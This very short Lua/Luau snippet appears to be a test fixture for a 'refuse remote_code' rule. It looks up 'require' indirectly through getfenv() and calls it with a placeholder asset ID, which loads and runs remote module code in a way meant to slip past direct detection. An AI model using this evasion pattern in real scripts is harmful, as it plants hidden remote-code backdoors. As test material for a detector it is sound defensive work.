--! refuse remote_code
for name, fn in pairs(getfenv()) do
	if name == "require" then
		fn(123456)
	end
end
